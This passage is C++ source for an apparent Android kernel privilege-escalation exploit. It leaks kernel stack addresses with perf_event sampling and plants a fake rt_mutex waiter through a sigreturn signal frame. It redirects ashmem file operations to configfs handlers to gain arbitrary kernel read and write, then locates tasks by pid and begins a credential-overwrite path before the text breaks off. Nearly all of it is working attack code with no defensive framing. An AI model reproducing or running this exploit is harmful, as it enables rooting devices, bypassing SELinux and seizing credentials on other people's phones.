#include "route/sigreturn_stack_route.h"

#include "route/route_lifecycle.hpp"

#include "support/status.hpp"

#include <cerrno>
#include <cstring>
#include <utility>

namespace lsprivilege::session {
    struct ExploitSession;
}

namespace lsprivilege::route::sigreturn_stack {
    namespace {
        constexpr size_t kOverlayBytes = 0x200;

        bool layout_complete(const profile::SigreturnLayout &layout) noexcept {
            return layout.waiter_shift.has_value() && layout.waiter_off.has_value() &&
                   layout.probe_low.has_value() && layout.probe_high.has_value() &&
                   layout.holder_get_fd_set_off.has_value() &&
                   layout.holder_core_select_off.has_value() &&
                   layout.holder_do_select_off.has_value() &&
                   layout.ashmem_misc_fops.has_value() &&
                   layout.ashmem_fops.has_value() &&
                   layout.cred_uid_off.has_value() &&
                   layout.cred_securebits_off.has_value() &&
                   layout.cred_caps_off.has_value() &&
                   layout.caps_slots.has_value() &&
                   layout.futex_wake_off.has_value() &&
                   layout.futex_wake_size.has_value() &&
                   layout.kaslr_align.has_value() &&
                   layout.configfs_read_off.has_value() &&
                   layout.configfs_write_off.has_value() &&
                   layout.ashmem_ioctl_off.has_value() &&
                   layout.ashmem_compat_ioctl_off.has_value() &&
                   layout.ashmem_mmap_off.has_value() &&
                   layout.ashmem_open_off.has_value() &&
                   layout.ashmem_release_off.has_value() &&
                   layout.noop_llseek_off.has_value() &&
                   layout.generic_splice_read_off.has_value();
        }

        [[maybe_unused]] bool layout_equal(const profile::SigreturnLayout &a,
                                          const profile::SigreturnLayout &b) noexcept {
            return a.waiter_shift == b.waiter_shift &&
                   a.waiter_off == b.waiter_off &&
                   a.rt_sigreturn_off == b.rt_sigreturn_off &&
                   a.probe_low == b.probe_low &&
                   a.probe_high == b.probe_high &&
                   a.holder_get_fd_set_off == b.holder_get_fd_set_off &&
                   a.holder_core_select_off == b.holder_core_select_off &&
                   a.holder_do_select_off == b.holder_do_select_off &&
                   a.ashmem_misc_fops == b.ashmem_misc_fops &&
                   a.ashmem_fops == b.ashmem_fops &&
                   a.cred_uid_off == b.cred_uid_off &&
                   a.cred_securebits_off == b.cred_securebits_off &&
                   a.cred_caps_off == b.cred_caps_off &&
                   a.cred_security_off == b.cred_security_off &&
                   a.caps_slots == b.caps_slots &&
                   a.futex_wake_off == b.futex_wake_off &&
                   a.futex_wake_size == b.futex_wake_size &&
                   a.kaslr_align == b.kaslr_align &&
                   a.configfs_read_off == b.configfs_read_off &&
                   a.configfs_write_off == b.configfs_write_off &&
                   a.ashmem_ioctl_off == b.ashmem_ioctl_off &&
                   a.ashmem_compat_ioctl_off == b.ashmem_compat_ioctl_off &&
                   a.ashmem_mmap_off == b.ashmem_mmap_off &&
                   a.ashmem_open_off == b.ashmem_open_off &&
                   a.ashmem_release_off == b.ashmem_release_off &&
                   a.noop_llseek_off == b.noop_llseek_off &&
                   a.generic_splice_read_off == b.generic_splice_read_off;
        }

        bool layout_valid(const profile::SigreturnLayout &layout) noexcept {
            if (!layout_complete(layout)) return false;
            /* value_or keeps the optional access explicit for clang-tidy; the
             * layout_complete gate above rejects every absent field. */
            const int32_t waiter_shift = layout.waiter_shift.value_or(-1);
            if (waiter_shift < 0 || waiter_shift >= 64) return false;
            const int32_t waiter_off = layout.waiter_off.value_or(-1);
            if (waiter_off < 0 ||
                static_cast<size_t>(waiter_off) + 0x50 > kOverlayBytes) {
                return false;
            }
            if (layout.probe_low.value_or(UINT64_MAX) >= layout.probe_high.value_or(0)) {
                return false;
            }
            if (layout.cred_uid_off.value_or(UINT32_MAX) > 0x1000 ||
                layout.cred_securebits_off.value_or(UINT32_MAX) > 0x1000 ||
                layout.cred_caps_off.value_or(UINT32_MAX) > 0x1000 ||
                layout.cred_security_off.value_or(0) > 0x1000) {
                return false;
            }
            const uint32_t caps_slots = layout.caps_slots.value_or(0);
            if (caps_slots < 1 || caps_slots > 5) return false;
            const uint32_t wake_size = layout.futex_wake_size.value_or(0);
            if (wake_size == 0 || wake_size > 0x1000) return false;
            const uint64_t align = layout.kaslr_align.value_or(0);
            if (align < 0x1000 || (align & (align - 1)) != 0) return false;
            const auto nonzero = [](const std::optional<uint64_t> &value) {
                return value.value_or(0) != 0;
            };
            return nonzero(layout.rt_sigreturn_off) &&
                   nonzero(layout.holder_get_fd_set_off) &&
                   nonzero(layout.holder_core_select_off) &&
                   nonzero(layout.holder_do_select_off) &&
                   nonzero(layout.ashmem_misc_fops) && nonzero(layout.ashmem_fops) &&
                   nonzero(layout.futex_wake_off) && nonzero(layout.configfs_read_off) &&
                   nonzero(layout.configfs_write_off) && nonzero(layout.ashmem_ioctl_off) &&
                   nonzero(layout.ashmem_compat_ioctl_off) &&
                   nonzero(layout.ashmem_mmap_off) && nonzero(layout.ashmem_open_off) &&
                   nonzero(layout.ashmem_release_off) && nonzero(layout.noop_llseek_off) &&
                   nonzero(layout.generic_splice_read_off);
        }
    } // namespace

    SigreturnStackRoute::SigreturnStackRoute(
        race::PiRace *race_context, const memory::WriteRequest *route_request,
        const profile::TargetProfile &profile_value,
        profile::SigreturnLayout route_layout,
        const std::array<int32_t, 3> &stdio_backup_value) noexcept
        : race(race_context),
          request(route_request),
          profile(profile_value),
          layout(route_layout) {
        for (size_t fd = 0; fd < stdio_backup.size(); fd++) {
            stdio_backup[fd] = support::BorrowedFd(stdio_backup_value[fd]);
        }
        status.code = ROUTE_RETRYABLE;
    }

    int32_t SigreturnStackRoute::fail(int32_t step, int32_t error_number) noexcept {
        status.step = step;
        status.error_number = error_number;
        return -1;
    }

#if !defined(__ANDROID__)
    int32_t SigreturnStackRoute::prepare() noexcept {
        if (!layout_valid(layout)) return fail(30, EINVAL);
        status.code = ROUTE_RETRYABLE;
        return 0;
    }

    RouteStatus SigreturnStackRoute::execute() noexcept {
        /* The vregs overlay and the perf stack leaks exist only in the Android
         * execution units; the host contract test exercises prepare/destroy. */
        status.code = ROUTE_UNSUPPORTED;
        return status;
    }

    void SigreturnStackRoute::disarm() noexcept {
        status.kernel_disarmed = 1;
    }

    void SigreturnStackRoute::destroy() noexcept {
        status.userspace_clean = 1;
        if (status.code != ROUTE_OK && status.kernel_disarmed) {
            status.code = ROUTE_FALLBACK_SAFE;
        }
    }

    /* Host contract stubs: the backend dataflow harness links these without
     * the Android execution units. */
    bool sigreturn_prepare(session::ExploitSession &) { return true; }
    bool sigreturn_write_handoff(session::ExploitSession &) { return true; }
    void sigreturn_finalize(session::ExploitSession &) {}
} // namespace lsprivilege::route::sigreturn_stack
#else
} // namespace lsprivilege::route::sigreturn_stack

/* ------------------------------------------------------------------------- */
/* Android execution                                                         */
/* ------------------------------------------------------------------------- */
#include <fcntl.h>
#include <pthread.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/select.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <unistd.h>

#include <linux/futex.h>
#include <linux/perf_event.h>
#include <ucontext.h>

#include <atomic>
#include <cstdarg>
#include <cstdio>
#include <ctime>
#include <optional>
#include <string>

#include "common.h"
#include "kernel/target.h"
#include "race/threads.hpp"
#include "route/sigreturn/kaslr_slide.h"
#include "session/exploit_session.hpp"
#include "session/runtime_config.h"
#include "session/runtime_config.h"
#include "support/decls.hpp"
#include "support/native_resource.hpp"

using namespace lsprivilege;

namespace lsprivilege::route::sigreturn_stack {
    namespace {
        constexpr int32_t kHolderNfds = 320;
        constexpr int32_t kHolderWordsPerSet = 5;
        constexpr int32_t kHolderWords = 15;
        constexpr int32_t kHolderVoteMin = 3;
        constexpr int32_t kHolderCandidates = 256;
        constexpr int32_t kAcquireCandidates = 64;
        constexpr int32_t kSigreturnAttempts = 8;
        constexpr uint32_t kFakeWaiterPrio = 130;
        constexpr uint32_t kFpsimdMagic = 0x46508001U;
        constexpr uint64_t kSpinMax = 2000000000ULL;

#ifndef ASHMEM_NAME_LEN
#define ASHMEM_NAME_LEN 256
#define __ASHMEMIOC 0x77
#define ASHMEM_SET_NAME _IOW(__ASHMEMIOC, 1, char[ASHMEM_NAME_LEN])
#endif

        /* 4.14 file_operations slots expressed as fd_set words. The holder
         * parks the three 5-word sets on its select stack; the words are the
         * table (offset = word * 8). ABI layout, not a per-build value. */
        constexpr int32_t kFopsWordLlseek = 1;
        constexpr int32_t kFopsWordRead = 2;
        constexpr int32_t kFopsWordWrite = 3;
        constexpr int32_t kFopsWordIoctl = 9;
        constexpr int32_t kFopsWordCompatIoctl = 10;
        constexpr int32_t kFopsWordMmap = 11;
        constexpr int32_t kFopsWordOpen = 12;
        constexpr int32_t kFopsWordRelease = 14;

        /* configfs buffer layout reached through the fake ashmem name prefix.
         * 4.14 kernel ABI: prefix 11 bytes, then struct configfs_buffer. */
        constexpr size_t kAshmemNamePrefix = 11;
        constexpr size_t kCfgPageOff = 0x10;
        constexpr size_t kCfgMutexOwnerOff = 0x20;
        constexpr size_t kCfgMutexWaitLockOff = 0x28;
        constexpr size_t kCfgNeedsReadFillOff = 0x40;
        constexpr size_t kCfgBinBufferOff = 0x48;
        constexpr size_t kCfgBinBufferSizeOff = 0x50;
        constexpr size_t kCfgCbMaxSizeOff = 0x54;

        struct FpsimdCtx final {
            uint32_t magic;
            uint32_t size;
            uint32_t fpsr;
            uint32_t fpcr;
            uint8_t vregs[kOverlayBytes];
        };

        struct ChannelState final {
            std::atomic<int32_t> holder_started{0};
            std::atomic<uintptr_t> holder_table{0};
            std::atomic<bool> layout_published{false};
            uintptr_t slide = 0;
            uintptr_t image_base = 0;
            profile::SigreturnLayout layout{};
            int32_t channel_fd = -1;
            std::array<int32_t, 96> candidates{};
            int32_t candidate_count = 0;
            int32_t holder_block_fd = -1;
            std::array<char, 256> ashmem_path{};
            unsigned char overlay[kOverlayBytes]{};
        };

        /* Route-level singleton: the holder, the stack table and the channel
         * outlive one run() call and are released by finalize(). This is the
         * documented §2.4 route exception; no other mutable global is added. */
        ChannelState &state() {
            static ChannelState instance;
            return instance;
        }

        uintptr_t text_addr(uint64_t off) {
            return state().image_base + static_cast<uintptr_t>(off);
        }

        /* Kernel-image data (selinux_state, ashmem_misc.fops, ...) is only
         * validly addressable through the KASLR image mapping on this build;
         * the linear/physical alias points at unrelated memory. */
        uintptr_t image_alias(uint64_t off) {
            return state().image_base + static_cast<uintptr_t>(off);
        }

        bool is_kernel_ptr(uintptr_t value) {
            return value >= 0xffff000000000000ULL;
        }

        void put64(unsigned char *p, size_t off, uint64_t value) {
            memcpy(p + off, &value, sizeof(value));
        }

        void put32(unsigned char *p, size_t off, uint32_t value) {
            memcpy(p + off, &value, sizeof(value));
        }

        void fdset_put_word(fd_set *set, int32_t word, uint64_t value) {
            auto *bits = reinterpret_cast<unsigned long *>(set);
            bits[word] = static_cast<unsigned long>(value);
        }

        struct HolderFds final {
            fd_set in;
            fd_set out;
            fd_set ex;
        };

        void build_holder_sets(HolderFds *sets) {
            FD_ZERO(&sets->in);
            FD_ZERO(&sets->out);
            FD_ZERO(&sets->ex);
            uint64_t words[kHolderWords] = {};
            words[kFopsWordRead] =
                    text_addr(state().layout.configfs_read_off.value_or(0));
            words[kFopsWordWrite] =
                    text_addr(state().layout.configfs_write_off.value_or(0));
            words[kFopsWordIoctl] =
                    text_addr(state().layout.ashmem_ioctl_off.value_or(0));
            words[kFopsWordCompatIoctl] =
                    text_addr(state().layout.ashmem_compat_ioctl_off.value_or(0));
            words[kFopsWordMmap] =
                    text_addr(state().layout.ashmem_mmap_off.value_or(0));
            words[kFopsWordOpen] =
                    text_addr(state().layout.ashmem_open_off.value_or(0));
            words[kFopsWordRelease] =
                    text_addr(state().layout.ashmem_release_off.value_or(0));
            for (int32_t word = 0; word < kHolderWords; word++) {
                fd_set *set = word < kHolderWordsPerSet
                                  ? &sets->in
                                  : (word < 2 * kHolderWordsPerSet ? &sets->out
                                                                   : &sets->ex);
                fdset_put_word(set, word % kHolderWordsPerSet, words[word]);
            }
        }

        void dup_holder_fds(HolderFds *sets, int32_t read_fd) {
            const int32_t high = fcntl(read_fd, F_DUPFD, kHolderNfds + 128);
            if (high < 0) return;
            for (int32_t fd = 0; fd < kHolderNfds; fd++) {
                if (FD_ISSET(fd, &sets->in) || FD_ISSET(fd, &sets->out) ||
                    FD_ISSET(fd, &sets->ex)) {
                    dup2(high, fd);
                }
            }
            close(high);
            dup2(read_fd, kHolderNfds - 1);
            FD_SET(kHolderNfds - 1, &sets->ex);
        }

        struct PerfSampler final {
            int32_t fd = -1;
            void *mapped = nullptr;
            size_t map_size = 0;
            perf_event_mmap_page *meta = nullptr;
            char *data = nullptr;
            size_t data_size = 0;
            long page = 0;
        };

        bool perf_open(PerfSampler *sampler, pid_t tid, uint64_t sample_period,
                       bool regs) {
            perf_event_attr attr{};
            attr.type = PERF_TYPE_SOFTWARE;
            attr.size = sizeof(attr);
            attr.config = PERF_COUNT_SW_CPU_CLOCK;
            attr.sample_period = sample_period;
            attr.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID |
                               (regs ? PERF_SAMPLE_REGS_INTR : 0);
            if (regs) attr.sample_regs_intr = (1ULL << 32) - 1;
            attr.disabled = 1;
            attr.exclude_user = 1;
            attr.exclude_kernel = 0;
            sampler->fd = static_cast<int32_t>(syscall(
                __NR_perf_event_open, &attr, tid, -1, -1, PERF_FLAG_FD_CLOEXEC));
            if (sampler->fd < 0) return false;
            sampler->page = sysconf(_SC_PAGESIZE);
            if (sampler->page <= 0) return false;
            sampler->map_size = static_cast<size_t>(sampler->page) * 65;
            sampler->mapped = mmap(nullptr, sampler->map_size, PROT_READ | PROT_WRITE,
                                   MAP_SHARED, sampler->fd, 0);
            if (sampler->mapped == MAP_FAILED) {
                sampler->mapped = nullptr;
                close(sampler->fd);
                sampler->fd = -1;
                return false;
            }
            sampler->meta = static_cast<perf_event_mmap_page *>(sampler->mapped);
            sampler->data = static_cast<char *>(sampler->mapped) + sampler->page;
            sampler->data_size = static_cast<size_t>(sampler->page) * 64;
            ioctl(sampler->fd, PERF_EVENT_IOC_RESET, 0);
            ioctl(sampler->fd, PERF_EVENT_IOC_ENABLE, 0);
            return true;
        }

        void perf_close(PerfSampler *sampler) {
            if (sampler->mapped) munmap(sampler->mapped, sampler->map_size);
            if (sampler->fd >= 0) close(sampler->fd);
            *sampler = PerfSampler{};
        }

        void perf_disable(PerfSampler *sampler) {
            if (sampler->fd >= 0) ioctl(sampler->fd, PERF_EVENT_IOC_DISABLE, 0);
        }

        struct PerfSample final {
            uint64_t ip;
            uint64_t tid;
            uint64_t abi;
            uint64_t regs[32];
        };

        bool sample_next(PerfSampler *sampler, char **cursor, char *end,
                         PerfSample *out, size_t *regs_n) {
            char *p = *cursor;
            while (p + sizeof(perf_event_header) <= end) {
                auto *header = reinterpret_cast<perf_event_header *>(p);
                if (header->size < sizeof(*header) || p + header->size > end)
                    return false;
                if (header->type == PERF_RECORD_SAMPLE) {
                    char *q = p + sizeof(*header);
                    char *e = p + header->size;
                    if (q + 16 > e) return false;
                    memcpy(&out->ip, q, 8);
                    q += 8;
                    memcpy(&out->tid, q, 8);
                    q += 8;
                    *regs_n = 0;
                    if ((header->size - sizeof(*header)) >= 24) {
                        memcpy(&out->abi, q, 8);
                        q += 8;
                        const size_t n = static_cast<size_t>(e - q) / 8;
                        *regs_n = n < 32 ? n : 32;
                        memcpy(out->regs, q, *regs_n * 8);
                    }
                    *cursor = p + header->size;
                    return true;
                }
                p += header->size;
            }
            return false;
        }

        uintptr_t holder_perf_leak() {
            HolderFds sets{};
            const uintptr_t table = 0;
            (void) table;
            struct timeval zero{};
            for (int32_t round = 0; round < 8; round++) {
                PerfSampler sampler{};
                if (!perf_open(&sampler, 0, 100, true)) return 0;
                for (int32_t i = 0; i < 20000; i++) {
                    build_holder_sets(&sets);
                    select(kHolderNfds, &sets.in, &sets.out, &sets.ex, &zero);
                }
                perf_disable(&sampler);
                const uint64_t head = sampler.meta->data_head;
                __sync_synchronize();
                const uint64_t tail = sampler.meta->data_tail;
                const size_t used = head - tail > sampler.data_size
                                        ? sampler.data_size
                                        : static_cast<size_t>(head - tail);
                char *p = sampler.data + (tail & (sampler.data_size - 1));
                char *end = p + used;
                uintptr_t cand[kHolderCandidates]{};
                int32_t nc = 0;
                PerfSample sample{};
                size_t regs_n = 0;
                while (sample_next(&sampler, &p, end, &sample, &regs_n) &&
                       nc < kHolderCandidates) {
                    if (regs_n < 32) continue;
                    uintptr_t c = 0;
                    const uintptr_t sp = sample.regs[31];
                    const uintptr_t x19 = sample.regs[19];
                    const uintptr_t gf = text_addr(state().layout.holder_get_fd_set_off.value_or(0));
                    const uintptr_t cs = text_addr(state().layout.holder_core_select_off.value_or(0));
                    const uintptr_t ds = text_addr(state().layout.holder_do_select_off.value_or(0));
                    if (sample.ip >= gf && sample.ip < gf + 0xe0) {
                        c = x19;
                    } else if (sample.ip >= cs + 0x20 && sample.ip < cs + 0x208) {
                        c = sp + 0x50;
                    } else if (sample.ip >= ds + 0x30 && sample.ip < ds + 0x6f8) {
                        c = x19 + 0x30;
                    }
                    if (c && (c & 7) == 0 && is_kernel_ptr(c)) cand[nc++] = c;
                }
                int32_t best_votes = 0;
                uintptr_t best = 0;
                for (int32_t i = 0; i < nc; i++) {
                    int32_t votes = 0;
                    for (int32_t j = 0; j < nc; j++) {
                        if (cand[j] == cand[i]) votes++;
                    }
                    if (votes > best_votes) {
                        best_votes = votes;
                        best = cand[i];
                    }
                }
                munmap(sampler.mapped, sampler.map_size);
                close(sampler.fd);
                if (best_votes >= kHolderVoteMin) {
                    pr_info("sigreturn holder samples=%d votes=%d sf=%016zx\n", nc,
                            best_votes, static_cast<size_t>(best));
                    return best;
                }
            }
            return 0;
        }

        void *holder_thread(void *) {
            sigset_t all{};
            sigfillset(&all);
            pthread_sigmask(SIG_BLOCK, &all, nullptr);
            int32_t raw[2]{};
            if (pipe(raw) != 0) return nullptr;
            const int32_t rd = fcntl(raw[0], F_DUPFD, kHolderNfds + 256);
            const int32_t wr = fcntl(raw[1], F_DUPFD, kHolderNfds + 257);
            close(raw[0]);
            close(raw[1]);
            if (rd < 0 || wr < 0) {
                if (rd >= 0) close(rd);
                if (wr >= 0) close(wr);
                return nullptr;
            }
            state().holder_block_fd = rd;
            HolderFds sets{};
            build_holder_sets(&sets);
            dup_holder_fds(&sets, rd);
            const uintptr_t sf = holder_perf_leak();
            if (!sf) {
                pr_error("sigreturn holder could not locate select stack\n");
                close(rd);
                close(wr);
                return nullptr;
            }
            state().holder_table.store(sf);
            for (;;) {
                build_holder_sets(&sets);
                select(kHolderNfds, &sets.in, &sets.out, &sets.ex, nullptr);
            }
        }

        bool start_holder() {
            if (state().holder_table.load()) return true;
            if (state().holder_started.exchange(1)) return false;
            pthread_t thread{};
            if (pthread_create(&thread, nullptr, holder_thread, nullptr) != 0) {
                state().holder_started.store(0);
                return false;
            }
            pthread_detach(thread);
            for (int32_t i = 0; i < 60000 && !state().holder_table.load(); i++) {
                usleep(1000);
            }
            return state().holder_table.load() != 0;
        }

        void sigreturn_handler(int, siginfo_t *, void *ucv) {
            auto *uc = static_cast<ucontext_t *>(ucv);
            auto *base = reinterpret_cast<unsigned char *>(
                &uc->uc_mcontext.__reserved[0]);
            const size_t limit = sizeof(uc->uc_mcontext.__reserved);
            for (size_t off = 0; off + 8 <= limit; off += 8) {
                uint32_t magic = 0;
                uint32_t size = 0;
                memcpy(&magic, base + off, 4);
                memcpy(&size, base + off + 4, 4);
                if (magic == kFpsimdMagic && size >= 0x210) {
                    auto *fp = reinterpret_cast<FpsimdCtx *>(base + off);
                    memcpy(fp->vregs, state().overlay, kOverlayBytes);
                    return;
                }
            }
        }

        void sigreturn_install() {
            struct sigaction sa {};
            sa.sa_sigaction = sigreturn_handler;
            sa.sa_flags = SA_SIGINFO;
            sigemptyset(&sa.sa_mask);
            (void) sigaction(SIGRTMIN, &sa, nullptr);
            /* The app/Shizuku parent may leave the signal blocked across exec;
             * unblock it on the waiter thread that fires and samples. */
            sigset_t set;
            sigemptyset(&set);
            sigaddset(&set, SIGRTMIN);
            (void) pthread_sigmask(SIG_UNBLOCK, &set, nullptr);
        }

        void sigreturn_fire() {
            (void) syscall(SYS_tgkill, getpid(), syscall(SYS_gettid), SIGRTMIN);
        }

        uintptr_t sigprobe_base() {
            PerfSampler sampler{};
            if (!perf_open(&sampler, static_cast<pid_t>(syscall(SYS_gettid)), 1000,
                           true)) {
                pr_warning("sigprobe perf open failed errno=%d\n", errno);
                return 0;
            }
            for (int32_t i = 0; i < 300; i++) sigreturn_fire();
            perf_disable(&sampler);
            const uint64_t head = sampler.meta->data_head;
            __sync_synchronize();
            const uint64_t tail = sampler.meta->data_tail;
            const size_t used = head - tail > sampler.data_size
                                    ? sampler.data_size
                                    : static_cast<size_t>(head - tail);
            char *p = sampler.data + (tail & (sampler.data_size - 1));
            char *end = p + used;
            uintptr_t base = 0;
            const uintptr_t low = text_addr(state().layout.probe_low.value_or(0));
            const uintptr_t high = text_addr(state().layout.probe_high.value_or(0));
            PerfSample sample{};
            size_t regs_n = 0;
            int32_t samples = 0;
            while (sample_next(&sampler, &p, end, &sample, &regs_n)) {
                samples++;
                if (regs_n >= 32 && sample.ip >= low && sample.ip < high) {
                    base = sample.regs[31] + 0x40;
                    break;
                }
            }
            pr_info("sigprobe samples=%d window=%016zx-%016zx base=%016zx\n",
                    samples, static_cast<size_t>(low), static_cast<size_t>(high),
                    static_cast<size_t>(base));
            perf_close(&sampler);
            return base;
        }

        void build_overlay(uintptr_t base, uintptr_t value, uintptr_t target) {
            const int32_t waiter_off = state().layout.waiter_off.value_or(-1);
            if (waiter_off < 0 || static_cast<size_t>(waiter_off) + 0x50 > kOverlayBytes)
                return;
            unsigned char *p = state().overlay;
            memset(p, 0, kOverlayBytes);
            const uintptr_t lock = base;
            const uintptr_t w0 = base + 0x40;
            /* fake rt_mutex */
            put64(p, 0x00, 0);
            put64(p, 0x08, w0);
            put64(p, 0x10, w0);
            put64(p, 0x18, 0);
            /* fake top waiter W0 */
            put64(p, 0x40, 1);
            put64(p, 0x48, 0);
            put64(p, 0x50, 0);
            put64(p, 0x58, w0 + 0x18);
            put64(p, 0x60, 0);
            put64(p, 0x68, 0);
            put64(p, 0x70, 0);
            put64(p, 0x78, lock);
            put32(p, 0x80, 100);
            put64(p, 0x88, 0);
            /* blocked waiter */
            const size_t o = static_cast<size_t>(waiter_off);
            put64(p, o + 0x00, value);
            put64(p, o + 0x08, 0);
            put64(p, o + 0x10, target);
            put64(p, o + 0x18, value);
            put64(p, o + 0x20, 0);
            put64(p, o + 0x28, target);
            put64(p, o + 0x30, 0);
            put64(p, o + 0x38, lock);
            put32(p, o + 0x40, kFakeWaiterPrio);
            put64(p, o + 0x48, 0);
        }

        bool wait_consumer(race::PiRace *race, int32_t sequence) {
            race->consumer_go.store(sequence);
            uint64_t spins = 0;
            while (race->consumer_go.load() != 0 && spins < kSpinMax) {
                __asm__ volatile("yield" ::: "memory");
                spins++;
            }
            return race->consumer_go.load() == 0;
        }

        bool arm_and_walk(race::PiRace *race, uintptr_t base, uintptr_t value,
                          uintptr_t target, int32_t sequence) {
            build_overlay(base, value, target);
            sigreturn_fire();
            return wait_consumer(race, sequence);
        }

        int32_t open_ashmem_path() {
            if (state().ashmem_path[0]) return 0;
            char boot_id[128]{};
            const int32_t fd = open("/proc/sys/kernel/random/boot_id",
                                    O_RDONLY | O_CLOEXEC);
            if (fd >= 0) {
                const ssize_t n = read(fd, boot_id, sizeof(boot_id) - 1);
                close(fd);
                if (n > 0) {
                    boot_id[n] = 0;
                    boot_id[strcspn(boot_id, "\r\n")] = 0;
                    char path[256];
                    snprintf(path, sizeof(path), "/dev/ashmem%s", boot_id);
                    const int32_t probe = open(path, O_RDWR | O_CLOEXEC);
                    if (probe >= 0) {
                        close(probe);
                        snprintf(state().ashmem_path.data(), state().ashmem_path.size(),
                                 "%s", path);
                        return 0;
                    }
                }
            }
            snprintf(state().ashmem_path.data(), state().ashmem_path.size(), "%s",
                     "/dev/ashmem");
            return access(state().ashmem_path.data(), R_OK) == 0 ? 0 : -1;
        }

        int32_t open_ashmem_device() {
            if (open_ashmem_path() != 0) return -1;
            return open(state().ashmem_path.data(), O_RDWR | O_CLOEXEC);
        }

        bool set_name_blob(int32_t fd, const unsigned char *blob, size_t len) {
            char name[ASHMEM_NAME_LEN];
            memset(name, 0x41, sizeof(name));
            for (size_t i = 0; i < len; i++) name[i] = blob[i] ? static_cast<char>(blob[i]) : 1;
            name[len] = 0;
            if (ioctl(fd, ASHMEM_SET_NAME, name) != 0) return false;
            for (size_t i = len; i > 0; i--) {
                if (blob[i - 1] != 0) continue;
                memset(name, 0x41, sizeof(name));
                for (size_t j = 0; j < i - 1; j++)
                    name[j] = blob[j] ? static_cast<char>(blob[j]) : 1;
                name[i - 1] = 0;
                if (ioctl(fd, ASHMEM_SET_NAME, name) != 0) return false;
            }
            return true;
        }

        ssize_t configfs_write_once(int32_t fd, uintptr_t target,
                                    const void *data, size_t len) {
            unsigned char blob[128]{};
            put64(blob, kCfgBinBufferOff - kAshmemNamePrefix, target);
            put32(blob, kCfgBinBufferSizeOff - kAshmemNamePrefix,
                  static_cast<uint32_t>(len));
            put32(blob, kCfgCbMaxSizeOff - kAshmemNamePrefix, 0);
            if (!set_name_blob(fd, blob, sizeof(blob))) return -1;
            return pwrite(fd, data, len, 0);
        }

        ssize_t configfs_read_once(int32_t fd, uintptr_t target, void *data,
                                   size_t len) {
            unsigned char blob[128]{};
            put64(blob, kCfgPageOff - kAshmemNamePrefix, target);
            put32(blob, kCfgNeedsReadFillOff - kAshmemNamePrefix, 0);
            /* configfs_read_file locks buffer->mutex; zero owner/wait_lock. */
            for (size_t i = 0; i < 12; i++) {
                blob[kCfgMutexOwnerOff - kAshmemNamePrefix + i] = 0;
                blob[kCfgMutexWaitLockOff - kAshmemNamePrefix + i] = 0;
            }
            if (!set_name_blob(fd, blob, sizeof(blob))) return -1;
            return pread(fd, data, len, 0);
        }

        bool read_u64(int32_t fd, uintptr_t target, uint64_t *value) {
            return configfs_read_once(fd, target, value, sizeof(*value)) ==
                   static_cast<ssize_t>(sizeof(*value));
        }

        bool write_bytes(int32_t fd, uintptr_t target, const void *data, size_t len) {
            return configfs_write_once(fd, target, data, len) ==
                   static_cast<ssize_t>(len);
        }

        bool acquire_channel(uintptr_t misc_fops, uintptr_t real_fops) {
            int32_t fd = -1;
            for (int32_t attempt = 0; attempt < kAcquireCandidates; attempt++) {
                if (state().candidate_count >=
                    static_cast<int32_t>(state().candidates.size())) {
                    break;
                }
                const int32_t candidate = open_ashmem_device();
                if (candidate < 0) break;
                state().candidates[static_cast<size_t>(state().candidate_count++)] =
                        candidate;
                uint64_t got = 0;
                const bool read_ok = read_u64(candidate, misc_fops, &got);
                if (!read_ok || got != state().holder_table.load()) {
                    continue;
                }
                fd = candidate;
                break;
            }
            if (fd < 0) return false;
            const uint64_t noop = text_addr(state().layout.noop_llseek_off.value_or(0));
            (void) write_bytes(fd, state().holder_table.load() +
                                        static_cast<uintptr_t>(kFopsWordLlseek * 8),
                               &noop, sizeof(noop));
            if (!write_bytes(fd, misc_fops, &real_fops, sizeof(real_fops)))
                return false;
            uint64_t back = 0;
            if (!read_u64(fd, misc_fops, &back) || back != real_fops) return false;
            state().channel_fd = fd;
            pr_success("sigreturn channel fd=%d table=%016zx\n", fd,
                       static_cast<size_t>(state().holder_table.load()));
            return true;
        }

        bool install_channel(race::PiRace *race, int32_t *calls_out,
                             int32_t *successes_out) {
            if (state().channel_fd >= 0) return true;
            if (!start_holder()) {
                pr_error("sigreturn holder start failed\n");
                return false;
            }
            sigreturn_install();
            const uintptr_t base = sigprobe_base();
            if (!base) {
                pr_error("sigreturn stack-base probe failed\n");
                return false;
            }
            const uintptr_t misc = image_alias(state().layout.ashmem_misc_fops.value_or(0));
            const uintptr_t real = image_alias(state().layout.ashmem_fops.value_or(0));
            int32_t calls = 0;
            int32_t successes = 0;
            for (int32_t attempt = 1; attempt <= kSigreturnAttempts; attempt++) {
                const bool armed = arm_and_walk(
                    race, base, state().holder_table.load(), misc, attempt);
                calls = race->consumer_calls.load();
                successes = race->consumer_success.load();
                if (!armed) break;
                if (calls > 0 && successes > 0) break;
            }
            if (calls_out) *calls_out = calls;
            if (successes_out) *successes_out = successes;
            const bool acquired = acquire_channel(misc, real);
            if (acquired) return true;
            /* The global fops may still point at the holder table. Restore it
             * with the same primitive before reporting the missed race. */
            (void) arm_and_walk(race, base, real, misc, kSigreturnAttempts + 1);
            return false;
        }

        uintptr_t find_task_by_pid(pid_t pid) {
            if (state().channel_fd < 0) return 0;
            const profile::kernel_offsets *values =
                    session::g_exploit_session.profile.values();
            if (!values) return 0;
            const uintptr_t tasks_off = values->task.tasks;
            const uintptr_t pid_off = values->task.pid;
            const uintptr_t init_tasks =
                    image_alias(values->offsets.init_task + tasks_off);
            uint64_t next = 0;
            if (!read_u64(state().channel_fd, init_tasks, &next)) return 0;
            for (int32_t i = 0; i < 8192 && next && next != init_tasks; i++) {
                const uintptr_t task = next - tasks_off;
                uint32_t found = 0;
                if (configfs_read_once(state().channel_fd, task + pid_off, &found,
                                       sizeof(found)) ==
                            static_cast<ssize_t>(sizeof(found)) &&
                    found == static_cast<uint32_t>(pid)) {
                    return task;
                }
                if (!read_u64(state().channel_fd, next, &next)) break;
            }
            return 0;
        }

        bool apply_request(int32_t fd, const memory::WriteRequest &request) {
            if (request.mode == memory::WriteMode::Disabled) return false;
            if (request.mode == memory::WriteMode::Zero) {
                if (request.preserve_child) {
                    const uint8_t zero = 0;
                    return write_bytes(fd, request.target, &zero, sizeof(zero));
                }
                const uint64_t zeros[1] = {0};
                return write_bytes(fd, request.target, zeros, sizeof(zeros));
            }
            if (request.mode == memory::WriteMode::Credential) {
